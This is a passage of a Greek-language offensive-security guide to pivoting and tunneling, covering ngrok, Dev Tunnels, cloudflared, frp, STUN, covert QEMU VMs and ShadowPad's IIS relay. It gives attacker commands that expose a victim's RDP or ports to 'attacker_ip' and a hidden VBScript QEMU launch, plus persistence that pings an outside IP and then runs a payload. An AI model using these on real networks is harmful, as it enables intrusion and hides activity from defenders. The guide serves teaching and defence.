- Λήψη προγράμματος-πελάτη:

```bash
tar xvzf ~/Downloads/ngrok-v3-stable-linux-amd64.tgz -C /usr/local/bin
chmod a+x ./ngrok
# Init configuration, with your token
./ngrok config edit
```

### <span class="translation-source-anchor" id="basic-usages"></span>Βασικές χρήσεις

**Τεκμηρίωση:** [https://ngrok.com/docs/getting-started/](https://ngrok.com/docs/getting-started/).

_Ο παράγοντας υποστηρίζει επίσης επιλογές ελέγχου ταυτότητας και TLS, όταν χρειάζεται.<sup>[[39]](#references)</sup>_

#### <span class="translation-source-anchor" id="tunneling-tcp"></span>Δημιουργία σήραγγας TCP

```bash
# Pointing to 0.0.0.0:4444
./ngrok tcp 4444
# Example of resulting link: 0.tcp.ngrok.io:12345
# Listen (example): nc -nvlp 4444
# Remote connect (example): nc $(dig +short 0.tcp.ngrok.io) 12345
```

#### <span class="translation-source-anchor" id="exposing-files-with-http"></span>Έκθεση αρχείων μέσω HTTP

```bash
./ngrok http file:///tmp/httpbin/
# Example of resulting link: https://abcd-1-2-3-4.ngrok.io/
```

#### <span class="translation-source-anchor" id="sniffing-http-calls"></span>Ανίχνευση κλήσεων HTTP

_Χρήσιμο για XSS, SSRF, SSTI ..._\
Ο αυτόνομος παράγοντας διαθέτει από προεπιλογή τη διεπαφή επιθεώρησης HTTP στη διεύθυνση `http://127.0.0.1:4040`· η διεπαφή αφορά την κίνηση HTTP.<sup>[[40]](#references)</sup>

#### <span class="translation-source-anchor" id="tunneling-internal-http-service"></span>Δημιουργία σήραγγας προς εσωτερική υπηρεσία HTTP

Η επιλογή `--host-header=rewrite` ξαναγράφει την κεφαλίδα HTTP `Host` της ανάντη σύνδεσης ώστε να αντιστοιχεί στην τοπική υπηρεσία.<sup>[[41]](#references)</sup>

```bash
./ngrok http localhost:8080 --host-header=rewrite
# Example of resulting link: https://abcd-1-2-3-4.ngrok.io/
# With basic auth
./ngrok http localhost:8080 --host-header=rewrite --auth="myuser:mysuperpassword"
```

#### <span class="translation-source-anchor" id="ngrokyaml-simple-configuration-example"></span>Απλό παράδειγμα διαμόρφωσης του ngrok.yaml

Αυτό χρησιμοποιεί το ngrok Agent Config v2· οι επώνυμες σήραγγες χρησιμοποιούν τα `proto` και `addr` και εκκινούνται με το `ngrok start`.<sup>[[42]](#references)</sup> Ανοίγει 3 σήραγγες:

- 2 TCP
- 1 HTTP με έκθεση στατικών αρχείων από το /tmp/httpbin/

```yaml
version: 2
tunnels:
  mytcp:
    addr: 4444
    proto: tcp
  anothertcp:
    addr: 5555
    proto: tcp
  httpstatic:
    proto: http
    addr: file:///tmp/httpbin/
```

## <span class="translation-source-anchor" id="microsoft-dev-tunnels"></span>Σήραγγες ανάπτυξης της Microsoft

Το Microsoft Dev Tunnels μπορεί να δημοσιεύσει μια τοπική υπηρεσία που βασίζεται σε TCP μέσω της υποδομής αναμετάδοσης της Microsoft. Το CLI του κεντρικού υπολογιστή δημιουργεί μια εξερχόμενη σήραγγα, ενώ το `devtunnel connect` αναδημιουργεί τη φιλοξενούμενη θύρα στον υπολογιστή-πελάτη· οι σήραγγες απαιτούν έλεγχο ταυτότητας από προεπιλογή, εκτός αν τα στοιχεία ελέγχου πρόσβασης χαλαρώσουν σκόπιμα.<sup>[[55]](#references)[[58]](#references)</sup>

```bash
# Compromised/pivot host: publish its local RDP service
# Save the tunnel ID printed by this command
devtunnel host -p 3389

# Operator host: authenticate as an authorized tunnel user and create
# a local 127.0.0.1:3389 forward to the hosted port
devtunnel connect <TUNNEL_ID>
xfreerdp /u:<USER> /v:127.0.0.1:3389
```

Αυτό μπορεί να εκθέσει RDP μέσω του `*.devtunnels.ms` χωρίς να ανοίξει νέα εισερχόμενη θύρα ακρόασης στην περίμετρο. Μπορεί επίσης να συνδυαστεί με μια σήραγγα εικονικού καναλιού RDP, όπως το `rdp2tcp`, μετατρέποντας τη συνεδρία RDP σε δεύτερο στάδιο pivot για αυθαίρετη κίνηση TCP.<sup>[[58]](#references)</sup>

Για τον εντοπισμό απειλών, συσχετίστε την εκτέλεση του Dev Tunnels CLI με κίνηση DNS/TLS προς το `*.devtunnels.ms` και μη αναμενόμενα συμβάντα εικονικού καναλιού RDP. Μια αυθεντικοποιημένη σήραγγα δεν είναι ακίνδυνη απλώς και μόνο επειδή χρησιμοποιεί αναμεταδότη που ανήκει στη Microsoft.<sup>[[58]](#references)</sup>

## <span class="translation-source-anchor" id="cloudflared-cloudflare-tunnel"></span>Cloudflared (σήραγγα Cloudflare)

Ο σύνδεσμος `cloudflared` του Cloudflare Tunnel δημιουργεί εξερχόμενες συνδέσεις· οι δημοσιευμένες εφαρμογές μπορούν να δρομολογούν HTTP, HTTPS, TCP, SSH και RDP, ενώ οι γρήγορες σήραγγες προορίζονται για ανάπτυξη HTTP.<sup>[[43]](#references)[[45]](#references)</sup>

### <span class="translation-source-anchor" id="quick-tunnel-one-liner"></span>Εντολή μίας γραμμής για γρήγορη σήραγγα

```bash
# Expose a local web service listening on 8080
cloudflared tunnel --url http://localhost:8080
# => Generates https://<random>.trycloudflare.com that forwards to 127.0.0.1:8080
```

### <span class="translation-source-anchor" id="socks5-origin-legacy-mode"></span>Προέλευση SOCKS5 (παρωχημένη λειτουργία)

Η παρωχημένη σημαία `--socks5` υποδεικνύει στο `cloudflared` ότι η τοπική προέλευση χρησιμοποιεί SOCKS5· δεν δημιουργεί τοπικό ακροατή SOCKS5. Για μια διαχειριζόμενη σήραγγα, το `originRequest.proxyType: socks` ρυθμίζει τη διαχείριση προέλευσης SOCKS5.<sup>[[44]](#references)</sup>

```bash
# Expose a local SOCKS5-speaking origin (legacy syntax)
cloudflared tunnel --url socks5://localhost:1080 --socks5
```

### <span class="translation-source-anchor" id="persistent-tunnels-with-dns"></span>Μόνιμες σήραγγες με DNS

Η διαμόρφωση μιας σήραγγας με τοπική διαχείριση χρησιμοποιεί τα πεζά κλειδιά `tunnel`, `credentials-file` και `url`, όπως φαίνεται παρακάτω.<sup>[[46]](#references)</sup>

```bash
cloudflared tunnel create mytunnel
cloudflared tunnel route dns mytunnel internal.example.com
# config.yml
tunnel: <TUNNEL-UUID>
credentials-file: /root/.cloudflared/<TUNNEL-UUID>.json
url: http://127.0.0.1:8000
```

Εκκινήστε τον σύνδεσμο:

```bash
cloudflared tunnel run mytunnel
```

Ο σύνδεσμος δημιουργεί εξερχόμενες συνδέσεις και, από προεπιλογή, διαπραγματεύεται QUIC με εναλλακτική μετάβαση σε HTTP/2· μην υποθέτετε ότι κάθε ανάπτυξη χρησιμοποιεί TCP/443. Εκτελέστε τον μόνο με τα απαιτούμενα για την ανάπτυξή σας δικαιώματα.<sup>[[43]](#references)[[47]](#references)</sup>

## <span class="translation-source-anchor" id="frp-fast-reverse-proxy"></span>FRP (Γρήγορος Αντίστροφος Διακομιστής Μεσολάβησης)

Το [`frp`](https://github.com/fatedier/frp) είναι ένας αντίστροφος διακομιστής μεσολάβησης γραμμένος σε Go, που υποστηρίζει **TCP, UDP, HTTP/S, STCP/SUDP, TCPMUX και XTCP**. Το XTCP χρησιμοποιεί διάτρηση οπών P2P, η επιτυχία της οποίας εξαρτάται από το NAT. Από την έκδοση **v0.53.0** , μπορεί να λειτουργήσει ως **πύλη σήραγγας SSH**, ώστε ένας κεντρικός υπολογιστής-στόχος να μπορεί να χρησιμοποιήσει το τυπικό πρόγραμμα-πελάτη OpenSSH χωρίς δυαδικό αρχείο `frpc`.<sup>[[48]](#references)[[49]](#references)[[50]](#references)</sup>

### <span class="translation-source-anchor" id="classic-reverse-tcp-tunnel"></span>Κλασική αντίστροφη σήραγγα TCP

```bash
# Attacker / server
./frps -c frps.toml            # listens on 0.0.0.0:7000

# Victim
./frpc -c frpc.toml            # will expose 127.0.0.1:3389 on frps:5000

# frpc.toml
serverAddr = "attacker_ip"
serverPort = 7000

[[proxies]]
name       = "rdp"
type       = "tcp"
localIP    = "127.0.0.1"
localPort  = 3389
remotePort = 5000
```

### <span class="translation-source-anchor" id="using-the-new-ssh-gateway-no-frpc-binary"></span>Χρήση της νέας πύλης SSH (χωρίς δυαδικό αρχείο frpc)

```bash
# On frps (attacker)
sshTunnelGateway.bindPort = 2200   # add to frps.toml
./frps -c frps.toml

# On victim (OpenSSH client only)
ssh -R :80:127.0.0.1:8080 v0@attacker_ip -p 2200 tcp --proxy_name web --remote_port 9000
```

Η παραπάνω εντολή δημοσιεύει τη θύρα **8080** του θύματος στη διεύθυνση **attacker_ip:9000** με χρήση του τυπικού προγράμματος-πελάτη OpenSSH, ενώ το `frps` παρέχει την πύλη.<sup>[[50]](#references)</sup>

## <span class="translation-source-anchor" id="stun-assisted-udp-back-connects"></span>Επανασυνδέσεις UDP με υποβοήθηση STUN

Τα αιτήματα STUN Binding που αποστέλλονται από μια υποδοχή UDP μπορούν να αποκαλύψουν τη δημόσια διεύθυνση IP και τη θύρα της όπως φαίνονται από τον διακομιστή, ενώ η περιοδική κίνηση διατηρεί ενεργή τη σύνδεση NAT. Ένας δημόσιος διακομιστής STUN δεν λειτουργεί ως αναμεταδότης για αυθαίρετα πακέτα ελέγχου.<sup>[[60]](#references)</sup> Μια σχεδιαστική προσέγγιση επανασύνδεσης που αναλύθηκε διατηρούσε την ίδια υποδοχή UDP για ένα σύντομο datagram ελέγχου, και στη συνέχεια χρησιμοποιούσε μια *ξεχωριστή εξερχόμενη σύνδεση TCP* για ανάκτηση και εκτέλεση εντολών μετά τη λήψη του εναύσματος.<sup>[[59]](#references)</sup>

Για να λάβει το πακέτο UDP του ελεγκτή, ο σχεδιασμός πρέπει και πάλι να κοινοποιήσει σε αυτόν την αντιστοίχιση και να συμμορφώνεται με την πολιτική φιλτραρίσματος του NAT. Το φιλτράρισμα που εξαρτάται από τη διεύθυνση ή τη θύρα μπορεί να δέχεται απαντήσεις από τον διακομιστή STUN, αλλά να απορρίπτει πακέτα από άλλο τελικό σημείο.<sup>[[60]](#references)[[61]](#references)</sup> Η διαδρομή συνάντησης της κερκόπορτας που αναλύθηκε δεν επαληθεύτηκε, οπότε οι επιτυχείς απαντήσεις STUN από μόνες τους δεν αποδεικνύουν ότι είναι προσβάσιμο το κανάλι ελέγχου της.<sup>[[59]](#references)</sup> Για ένα διαφορετικό πρωτόκολλο με ρητή διαδικασία συνάντησης και εναλλακτική λύση αναμετάδοσης, δείτε [τη διέλευση NAT για κάμερες PPPP](../network-services-pentesting/32100-udp-pentesting-pppp-cs2-p2p-cameras.md#nat-traversal-and-transport).

## <span class="translation-source-anchor" id="covert-vm-based-tunnels-with-qemu"></span>Κρυφές σήραγγες βασισμένες σε VM με QEMU

Η δικτύωση λειτουργίας χρήστη του QEMU δεν απαιτεί δικαιώματα root ή διαχειριστή για το εικονικό δίκτυο, ενώ το `-netdev user,hostfwd=...` ανακατευθύνει συνδέσεις TCP, UDP, ή UNIX από τον κεντρικό υπολογιστή προς το guest.<sup>[[51]](#references)</sup> Η TrustedSec κατέγραψε ένα QEMU VM με Tiny Core και μια απόπειρα αντίστροφης σήραγγας SSH σε περιστατικό όπου το EDR που εστιάζει στον κεντρικό υπολογιστή θα μπορούσε να μην εντοπίσει δραστηριότητα μέσα στο guest.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="quick-one-liner"></span>Γρήγορη εντολή μίας γραμμής

```powershell
# Windows victim (user-mode networking; no TAP driver is needed for this example)
qemu-system-x86_64.exe ^
   -m 256M ^
   -drive file=tc.qcow2,if=ide ^
   -netdev user,id=n0,hostfwd=tcp::2222-:22 ^
   -device e1000,netdev=n0 ^
   -nographic
```

• Η παραπάνω εντολή εκκινεί ένα guest **Tiny Core Linux** με 256 MiB μνήμης guest και μια εικόνα δίσκου qcow2· η εικόνα δίσκου δεν είναι δίσκος στη RAM.
• Η θύρα **2222/tcp** στον κεντρικό υπολογιστή Windows προωθείται διαφανώς στη θύρα **22/tcp** μέσα στο guest.  
• Από την οπτική του επιτιθέμενου, ο στόχος απλώς εκθέτει τη θύρα 2222· τα πακέτα που φτάνουν σε αυτήν διαχειρίζονται από τον διακομιστή SSH που εκτελείται στο VM.

### <span class="translation-source-anchor" id="launching-stealthily-through-vbscript"></span>Κρυφή εκκίνηση μέσω VBScript

Η TrustedSec παρατήρησε εκκινήσεις QEMU μέσω VBS και εικόνες Tiny Core στο παραπάνω περιστατικό.<sup>[[1]](#references)</sup>

```vb
' update.vbs – lived in C:\ProgramData\update
Set o = CreateObject("Wscript.Shell")
o.Run "stl.exe -m 256M -drive file=tc.qcow2,if=ide -netdev user,id=n0,hostfwd=tcp::2222-:22", 0
```

Η εκτέλεση του σεναρίου με `cscript.exe //B update.vbs` διατηρεί το παράθυρο κρυφό.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="in-guest-persistence"></span>Μονιμότητα μέσα στο guest

Το περιστατικό που αναφέρεται περιγράφει μονιμότητα στο stateless guest Tiny Core μέσω των `/opt/bootlocal.sh` και `/opt/filetool.lst`:<sup>[[1]](#references)</sup>

1. Αποθέστε το payload στο `/opt/123.out`  
2. Προσθέστε στο τέλος του `/opt/bootlocal.sh`:

   ```sh
   while ! ping -c1 45.77.4.101; do sleep 2; done
   /opt/123.out
   ```

3. Προσθέστε τα `home/tc` και `opt` στο `/opt/filetool.lst`, ώστε κατά τον τερματισμό να συμπεριληφθεί το payload στο `mydata.tgz`.

### <span class="translation-source-anchor" id="telemetry-considerations"></span>Ζητήματα τηλεμετρίας

• Στον κεντρικό υπολογιστή εξακολουθούν να είναι ορατά η διεργασία QEMU, η εικόνα qcow2 και κάθε ακροατής που προωθείται από τον κεντρικό υπολογιστή.
• Οι σαρώσεις διεργασιών μόνο στον κεντρικό υπολογιστή ενδέχεται να μην εξετάζουν τις διεργασίες του guest, αλλά η εικονικοποίηση δεν εγγυάται αποφυγή εντοπισμού· η τηλεμετρία δικτύου, QEMU και εικόνων μπορεί και πάλι να το αποκαλύψει.<sup>[[1]](#references)[[51]](#references)</sup>

### <span class="translation-source-anchor" id="defender-tips"></span>Συμβουλές για αμυνόμενους

• Δημιουργήστε ειδοποίηση για **μη αναμενόμενα δυαδικά αρχεία QEMU/VirtualBox/KVM** σε διαδρομές όπου μπορούν να γράψουν οι χρήστες.  
• Αποκλείστε εξερχόμενες συνδέσεις που προέρχονται από το `qemu-system*.exe`.  
• Αναζητήστε σπάνιες θύρες ακρόασης (2222, 10022, …) που ξεκινούν να ακούν αμέσως μετά την εκκίνηση του QEMU.

## <span class="translation-source-anchor" id="iishttpsys-relay-nodes-via-httpaddurl-shadowpad"></span>Κόμβοι αναμετάδοσης IIS/HTTP.sys μέσω `HttpAddUrl` (ShadowPad)

Η Check Point περιγράφει τη μονάδα IIS του ShadowPad ως μέσο μετατροπής παραβιασμένων διακομιστών ιστού της περιμέτρου σε κόμβους backdoor και αναμετάδοσης, με δέσμευση προθεμάτων URL μέσω του `HttpAddUrl`.<sup>[[3]](#references)</sup>

Η ίδια αναφορά αναλύει τις προεπιλεγμένες ρυθμίσεις, τους ακροατές wildcard, την αποκρυπτογράφηση πακέτων, τις ουρές αναμετάδοσης και την τηλεμετρία αποσφαλμάτωσης που συνοψίζονται παρακάτω.<sup>[[3]](#references)</sup>

* **Προεπιλεγμένες ρυθμίσεις** – αν η διαμόρφωση JSON της μονάδας παραλείπει τιμές, χρησιμοποιεί ως εναλλακτικές εύλογες προεπιλογές IIS (`Server: Microsoft-IIS/10.0`, `DocumentRoot: C:\inetpub\wwwroot`, `ErrorPage: C:\inetpub\custerr\en-US\404.htm`). Έτσι, το IIS απαντά στη νόμιμη κίνηση με τη σωστή εμπορική ταυτότητα.
* **Παρεμβολή wildcard** – οι χειριστές παρέχουν μια λίστα προθεμάτων URL, διαχωρισμένων με ελληνικό ερωτηματικό (wildcards σε host και διαδρομή). Η μονάδα καλεί το `HttpAddUrl` για κάθε καταχώριση, ώστε το HTTP.sys να δρομολογεί τα αιτήματα που ταιριάζουν στον κακόβουλο χειριστή· τα αιτήματα που δεν ταιριάζουν επιστρέφουν στην κανονική συμπεριφορά του IIS.
* **Κρυπτογραφημένο πρώτο πακέτο** – τα δύο πρώτα byte του σώματος του αιτήματος περιέχουν τον σπόρο για μια προσαρμοσμένη γεννήτρια ψευδοτυχαίων αριθμών 32 bit. Κάθε επόμενο byte υποβάλλεται σε XOR με τη δημιουργούμενη ροή κλειδιού πριν από την ανάλυση του πρωτοκόλλου:

  ```python
  def decrypt_first_packet(buf):
      seed = buf[0] | (buf[1] << 8)
      num = seed & 0xFFFFFFFF
      out = bytearray(buf)
      for i in range(2, len(out)):
          hi = (num >> 16) & 0xFFFF
          num = (hi * 0x7093915D - num * 0x6EA30000 + 0x06B0F0E3) & 0xFFFFFFFF
          out[i] ^= num & 0xFF
      return out
  ```

* **Ενορχήστρωση αναμετάδοσης** – η μονάδα διατηρεί δύο λίστες: «διακομιστές» (κόμβοι upstream) και «πελάτες» (downstream εμφυτεύματα). Οι καταχωρίσεις αφαιρούνται αν δεν ληφθεί heartbeat εντός περίπου 30 δευτερολέπτων. Όταν και οι δύο λίστες δεν είναι κενές, συνδέει τον πρώτο υγιή διακομιστή με τον πρώτο υγιή πελάτη και απλώς προωθεί byte μεταξύ των socket τους μέχρι να κλείσει η μία πλευρά.
* **Τηλεμετρία αποσφαλμάτωσης** – η προαιρετική καταγραφή αποθηκεύει τη διεύθυνση IP προέλευσης, τη διεύθυνση IP προορισμού και το συνολικό πλήθος byte που προωθήθηκαν για κάθε σύνδεση. Οι ερευνητές χρησιμοποίησαν αυτά τα ίχνη για να ανασυνθέσουν το δίκτυο ShadowPad που εκτεινόταν σε πολλαπλά θύματα.

---

## <span class="translation-source-anchor" id="other-tools-to-check"></span>Άλλα εργαλεία που αξίζει να δείτε

- [https://github.com/securesocketfunneling/ssf](https://github.com/securesocketfunneling/ssf)
- [https://github.com/z3APA3A/3proxy](https://github.com/z3APA3A/3proxy)

## <span class="translation-source-anchor" id="references"></span>Πηγές

- [1] [Κρυμμένοι στις σκιές: κρυφές σήραγγες μέσω εικονικοποίησης QEMU](https://trustedsec.com/blog/hiding-in-the-shadows-covert-tunnels-via-qemu-virtualization)
- [2] [Check Point Research – Πριν από το ToolShell: διερευνώντας τις προηγούμενες επιχειρήσεις ransomware της Storm-2603](https://research.checkpoint.com/2025/before-toolshell-exploring-storm-2603s-previous-ransomware-operations/)
- [3] [Check Point Research – Μέσα στον Ink Dragon: αποκαλύπτοντας το δίκτυο αναμετάδοσης και τον εσωτερικό μηχανισμό μιας μυστικής επιθετικής επιχείρησης](https://research.checkpoint.com/2025/ink-dragons-relay-network-and-offensive-operation/)
- [4] [Αρχείο README του Evil-WinRM](https://raw.githubusercontent.com/Hackplayers/evil-winrm/master/README.md)
- [5] [Οδηγός αναφοράς Nmap: παράκαμψη περιορισμών τείχους προστασίας/IDS](https://nmap.org/book/man-bypass-firewalls-ids.html)
- [6] [Εγχειρίδιο ssh του OpenBSD](https://man.openbsd.org/ssh)
- [7] [Εγχειρίδιο sshd_config του OpenBSD](https://man.openbsd.org/sshd_config)
- [8] [Σημειώσεις έκδοσης του OpenSSH 9.6](https://www.openssh.org/txt/release-9.6)
- [9] [Αρχείο README του sshuttle](https://raw.githubusercontent.com/sshuttle/sshuttle/master/README.rst)
- [10] [Metasploit: pivoting στο Metasploit](https://docs.metasploit.com/docs/using-metasploit/intermediate/pivoting-in-metasploit.html)
- [11] [Τεκμηρίωση της μονάδας socks_proxy του Metasploit](https://raw.githubusercontent.com/rapid7/metasploit-framework/master/documentation/modules/auxiliary/server/socks_proxy.md)
- [12] [Τεκμηρίωση της μονάδας autoroute του Metasploit](https://raw.githubusercontent.com/rapid7/metasploit-framework/master/documentation/modules/post/multi/manage/autoroute.md)
- [13] [Cobalt Strike: διακομιστής μεσολάβησης SOCKS](https://hstechdocs.helpsystems.com/manuals/cobaltstrike/current/userguide/content/topics/pivoting_socks-proxy.htm)
- [14] [Cobalt Strike: αντίστροφη προώθηση θύρας](https://hstechdocs.helpsystems.com/manuals/cobaltstrike/current/userguide/content/topics/pivoting_reverse-port-forward.htm)
- [15] [Αρχείο README του reGeorg](https://raw.githubusercontent.com/sensepost/reGeorg/master/README.md)
- [16] [Αρχείο README του Chisel](https://raw.githubusercontent.com/jpillora/chisel/master/README.md)
- [17] [Γρήγορη εκκίνηση του Ligolo-ng](https://docs.ligolo.ng/Quickstart/)
- [18] [Ακροατές του Ligolo-ng](https://docs.ligolo.ng/Listeners/)
- [19] [Το localhost του Ligolo-ng](https://docs.ligolo.ng/Localhost/)
- [20] [README του rpivot](https://raw.githubusercontent.com/klsecservices/rpivot/master/README.md)
- [21] [Εγχειρίδιο του socat](https://man7.org/linux/man-pages/man1/socat.1.html)
- [22] [Εγχειρίδιο του PuTTY Plink](https://the.earth.li/~sgtatham/putty/0.84/htmldoc/Chapter7.html)
- [23] [Επιλογές γραμμής εντολών του PuTTY](https://the.earth.li/~sgtatham/putty/0.84/htmldoc/Chapter3.html)
- [24] [Εντολή portproxy της διεπαφής netsh της Microsoft](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/netsh-interface)
- [25] [README του SocksOverRDP](https://raw.githubusercontent.com/nccgroup/SocksOverRDP/master/README.md)
- [26] [Τεκμηρίωση του Proxifier](https://www.proxifier.com/docs/win-v4/)
- [27] [Κανόνες Proxification του Proxifier](https://www.proxifier.com/docs/win-v3/rules.htm)
- [28] [Εγχειρίδιο του OpenVPN 2.7](https://openvpn.net/community-docs/community-articles/openvpn-2-7-manual.html)
- [29] [Cntlm](https://cntlm.sourceforge.net/)
- [30] [README του YARP](https://raw.githubusercontent.com/dotnet/yarp/main/README.md)
- [31] [README του iodine](https://code.kryo.se/iodine/README.html)
- [32] [README του dnscat2](https://raw.githubusercontent.com/iagox86/dnscat2/master/README.md)
- [33] [README του dnscat2-powershell](https://raw.githubusercontent.com/lukebaggett/dnscat2-powershell/master/README.md)
- [34] [README του proxychains-ng](https://raw.githubusercontent.com/rofl0r/proxychains-ng/master/README)
- [35] [proxyresolv](https://github.com/haad/proxychains/blob/master/src/proxyresolv)
- [36] [RFC 1035: Ονόματα τομέων - Υλοποίηση και προδιαγραφές](https://www.rfc-editor.org/rfc/rfc1035)
- [37] [Hans](https://code.gerade.org/hans/)
- [38] [README του ptunnel-ng](https://raw.githubusercontent.com/utoni/ptunnel-ng/master/README.md)
- [39] [Διεπαφή CLI του ngrok Agent](https://ngrok.com/docs/agent/cli)
- [40] [Διεπαφή επιθεώρησης ιστού του ngrok](https://ngrok.com/docs/agent/web-inspection-interface)
- [41] [Εικονικοί κεντρικοί υπολογιστές του ngrok](https://ngrok.com/docs/using-ngrok-with/virtualHosts)
- [42] [Διαμόρφωση v2 του ngrok Agent](https://ngrok.com/docs/agent/config/v2)
- [43] [Επισκόπηση του Cloudflare Tunnel](https://developers.cloudflare.com/tunnel/)
- [44] [Παράμετροι προέλευσης του Cloudflare Tunnel](https://developers.cloudflare.com/tunnel/advanced/origin-parameters/)
- [45] [Ρύθμιση του Cloudflare Tunnel](https://developers.cloudflare.com/tunnel/setup/)
- [46] [Αρχείο διαμόρφωσης του Cloudflare Tunnel](https://developers.cloudflare.com/cloudflare-one/networks/connectors/cloudflare-tunnel/do-more-with-tunnels/local-management/configuration-file/)
- [47] [Παράμετροι εκτέλεσης του Cloudflare Tunnel](https://developers.cloudflare.com/tunnel/advanced/run-parameters/)
- [48] [Έννοιες του frp](https://gofrp.org/en/docs/concepts/)
- [49] [frp XTCP](https://gofrp.org/en/docs/features/xtcp/)
- [50] [Πύλη σήραγγας SSH του frp](https://gofrp.org/en/docs/features/common/ssh/)
- [51] [Τεκμηρίωση δικτύωσης του QEMU](https://www.qemu.org/docs/master/system/devices/net.html)
- [52] [README του wstunnel](https://github.com/erebe/wstunnel/blob/main/README.md)
- [53] [Αποθετήριο πηγαίου κώδικα BOFScale της NetSPI](https://github.com/NetSPI/BOFscale)
- [54] [BOFScale: Tailnet με πρόσοψη CDN από BOF-PE](https://www.netspi.com/blog/technical-blog/red-teaming/bofscale-a-cdn-fronted-tailnet-from-a-bof-pe/)
- [55] [Microsoft Learn - Εντολές CLI του Dev Tunnels](https://learn.microsoft.com/en-us/azure/developer/dev-tunnels/cli-commands)
- [56] [V-E-O/rdp2tcp](https://github.com/V-E-O/rdp2tcp)
- [57] [Fortra Impacket - atexec.py](https://github.com/fortra/impacket/blob/master/examples/atexec.py)
- [58] [NightEagle APT: GhostContainer και διοχέτευση μέσω σήραγγας](https://securelist.com/tr/nighteagle-apt-ghostcontainer-and-tunneling/121323/)
- [59] [FortiGuard Labs - Η κερκόπορτα ClingSTUN για Linux καταχράται δημόσιες υποδομές STUN](https://www.fortinet.com/blog/threat-research/clingstun-linux-backdoor-abuses-public-stun-infrastructure)
- [60] [RFC 8489 - Βοηθητικά προγράμματα διέλευσης συνεδριών για NAT (STUN)](https://www.rfc-editor.org/rfc/rfc8489.html)
- [61] [RFC 4787 - Απαιτήσεις συμπεριφοράς NAT για unicast UDP](https://www.rfc-editor.org/rfc/rfc4787.html)
- [62] [README του Tailcat](https://github.com/tailscale/tailcat/blob/main/README.md)
- [63] [Malwarebytes - Το κακόβουλο λογισμικό Kothamine χρησιμοποιεί το tailcat της Tailscale για να αποφεύγει τον εντοπισμό στο δίκτυο](https://www.malwarebytes.com/blog/threat-intel/2026/09/kothamine-malware-uses-tailscales-tailcat-to-evade-network-detection)
- [64] [README του Yggstack](https://github.com/yggdrasil-network/yggstack)
- [65] [Διαμόρφωση του Yggdrasil: σύνδεση με ομότιμους κόμβους](https://yggdrasil-network.github.io/configuration.html)
- [66] [Συχνές ερωτήσεις για το Yggdrasil: ανωνυμία και διασυνδέσεις ομότιμων κόμβων](https://yggdrasil-network.github.io/faq.html)
- [67] [ESET Research: Κερκόπορτα MythicRatatoskr με υποστήριξη Yggdrasil](https://www.welivesecurity.com/en/eset-research/mythicratatoskr-yggdrasil-enabled-backdoor-deployed-uac0099-sandworm-collaboration)
- [68] [Check Point Research - Δεν είναι χρυσός ό,τι λάμπει](https://research.checkpoint.com/2026/not-all-that-glitters-is-gold-tracking-copperdragons-sparrow-framework-around-the-globe/)
